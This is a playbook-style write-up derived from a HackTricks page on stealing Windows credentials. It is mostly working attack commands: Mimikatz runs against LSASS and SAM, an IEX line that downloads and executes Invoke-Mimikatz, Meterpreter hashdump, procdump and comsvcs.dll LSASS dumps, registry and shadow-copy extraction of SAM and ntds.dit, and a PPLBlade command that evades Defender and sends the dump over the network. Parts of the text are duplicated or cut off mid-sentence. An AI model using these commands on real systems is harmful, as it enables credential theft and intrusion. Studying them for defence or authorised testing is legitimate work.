# Stealing Windows Credentials

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67BA74693A06D073`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/stealing-credentials/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/stealing-credentials/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Right click on the Task Bar and click on Task Manager 2. Click on More details 3. Search for "Local Security Authority Process" process in the Processes tab 4. Right click on "Local Security Authority Process" process and click on "Create dump file".

## Concept

1. Right click on the Task Bar and click on Task Manager 2. Click on More details 3. Search for "Local Security Authority Process" process in the Processes tab 4. Right click on "Local Security Authority Process" process and click on "Create dump file".

## Objective

Reproduce the documented solution for Stealing Windows Credentials and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Credentials Mimikatz
- Invoke-Mimikatz
- Credentials with Meterpreter
- Procdump + Mimikatz

## Tools

file, crackmapexec, impacket

## Phases

### analysis: Credentials Mimikatz

Find other things that Mimikatz can do in this page.

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token:<REDACTED_SECRET>
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token:<REDACTED_SECRET>" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

### analysis: Invoke-Mimikatz

Learn about some possible credentials protections here. This protections could prevent Mimikatz from extracting some credentials.

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token:<REDACTED_SECRET>" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

### analysis: Credentials with Meterpreter

Use the Credentials Plugin that I have created to search for passwords and hashes inside the victim.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token:<REDACTED_SECRET>" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

### exfiltration: Procdump + Mimikatz

As Procdump from SysInternals is a legitimate Microsoft tool, it's not detected by Defender.\ You can use this tool to dump the lsass process, download the dump and extract the credentials locally from the dump. {% code title="Dump lsass" %} {% code title="Extract credentials from the dump" %} This process is done automatically with SprayKatz: ./spraykatz.py -u H4x0r -p L0c4L4dm1n -t {target_ip}/24 Note: Some AV may detect as malicious the use of procdump.exe to dump lsass.exe, this is because t

```bash
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

### exfiltration: Procdump + Mimikatz (command 2)

As Procdump from SysInternals is a legitimate Microsoft tool, it's not detected by Defender.\ You can use this tool to dump the lsass process, download the dump and extract the credentials locally from the dump. {% code title="Dump lsass" %} {% code title="Extract credentials from the dump" %} This process is done automatically with SprayKatz: ./spraykatz.py -u H4x0r -p L0c4L4dm1n -t {target_ip}/24 Note: Some AV may detect as malicious the use of procdump.exe to dump lsass.exe, this is because t

```c
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

### exfiltration: Dumping lsass with **comsvcs.dll**

A DLL named comsvcs.dll found in C:\Windows\System32 is responsible for dumping process memory in the event of a crash. This DLL includes a function named MiniDumpW, designed to be invoked using rundll32.exe.\ It is irrelevant to use the first two arguments, but the third one is divided into three components. The process ID to be dumped constitutes the first component, the dump file location represents the second, and the third component is strictly the word full. No alternative options exist.\

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump  lsass.dmp full
```

### exfiltration: Dumping lsass with procdump

Procdump is a Microsoft signed binary which is a part of sysinternals suite.

**Expected:** Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp

### exfiltration: Dumpin lsass with PPLBlade

PPLBlade is a Protected Process Dumper Tool that support obfuscating memory dump and transferring it on remote workstations without dropping it onto the disk. Key functionalities: 1. Bypassing PPL protection 2. Obfuscating memory dump files to evade Defender signature-based detection mechanisms 3. Uploading memory dump with RAW and SMB upload methods without dropping it onto the disk (fileless dump) {% code overflow="wrap" %}

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip {target_ip} --port 1234
```

### analysis: From Registry

The easiest way to steal those files is to get a copy from the registry: Download those files to your Kali machine and extract the hashes using:

**Expected:** reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
...
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL

### analysis: Using vssadmin

vssadmin binary is only available in Windows Server versions But you can do the same from Powershell. This is an example of how to copy the SAM file (the hard drive used is "C:" and its saved to C:\users\Public) but you can use this for copying any protected file: Code from the book: https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

### analysis: Using vssadmin (command 2)

vssadmin binary is only available in Windows Server versions But you can do the same from Powershell. This is an example of how to copy the SAM file (the hard drive used is "C:" and its saved to C:\users\Public) but you can use this for copying any protected file: Code from the book: https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
$voume.Delete();if($notrunning -eq 1){$service.Stop()}
```

### analysis: Invoke-NinjaCopy

Finally, you could also use the PS script Invoke-NinjaCopy to make a copy of SAM, SYSTEM and ntds.dit.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/stealing-credentials/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/stealing-credentials/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
